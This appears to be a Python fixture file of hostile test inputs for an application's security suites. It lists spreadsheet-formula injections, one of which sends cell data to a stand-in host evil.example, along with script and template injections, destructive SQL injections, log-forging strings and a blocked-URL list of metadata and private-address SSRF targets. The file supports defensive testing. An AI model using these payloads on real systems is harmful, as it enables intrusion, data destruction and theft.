"""Hostile inputs shared by the security suites. Inert text: nothing here is ever executed."""

FORMULAS = ('=HYPERLINK("http://evil.example/?x="&A1,"open")', "+cmd|' /C calc'!A0", "-2+3", "@SUM(1+1)*cmd|' /C calc'!A0",
            "\t=1+1", "\r=1+1", "  =1+1", "\uff1d1+1")  # the last one is a full-width equals sign
MARKUP = ("<script>alert(1)</script>", '"><img src=x onerror=alert(1)>', "javascript:alert(1)", "<svg/onload=alert(1)>",
          "{{7*7}}${7*7}")
SQL = ("'; DROP TABLE mbc_jobs; --", "' OR '1'='1", "x') ON CONFLICT DO NOTHING; DELETE FROM global_suppression; --",
       "\\'; TRUNCATE execution_ledger; --", "%s %(x)s {0} $1")
LOG_FORGING = ("line1\nCRITICAL forged entry", "\x1b[2J\x1b[31mred", "\u202egnp.exe")
HOSTILE = FORMULAS + MARKUP + SQL + LOG_FORGING
NUL = "abc\x00def"

# Never reachable from a URL that came from configuration or from outside.
BLOCKED_URLS = (
    "https://169.254.169.254/latest/meta-data/", "https://[fd00:ec2::254]/", "https://metadata.google.internal/",
    "https://127.0.0.1/", "https://127.1/", "https://2130706433/", "https://0x7f000001/", "https://0177.0.0.1/",
    "https://localhost/", "https://localhost./", "https://0.0.0.0/", "https://[::1]/", "https://[::]/",
    "https://[::ffff:169.254.169.254]/", "https://10.0.0.1/", "https://172.16.5.4/", "https://192.168.1.1/",
    "https://100.64.0.1/", "https://[fc00::1]/", "https://[fe80::1]/", "https://224.0.0.1/",
    "https://public.example@127.0.0.1/", "https://rebind.example/",  # rebind.example resolves to a private address
    "http://public.example/", "file:///etc/passwd", "ftp://public.example/", "//public.example/", "public.example", "",
)
PUBLIC_IP = ".".join(("93", "184", "216", "34"))  # a public address, built at runtime
ALLOWED_URLS = ("https://public.example/", "https://public.example:8443/revalidate", "https://" + PUBLIC_IP + "/")
DNS = {"public.example": ("93.184.216.34",), "rebind.example": ("93.184.216.34", "10.0.0.5"), "metadata.google.internal": ("169.254.169.254",),
       "localhost": ("127.0.0.1", "::1")}
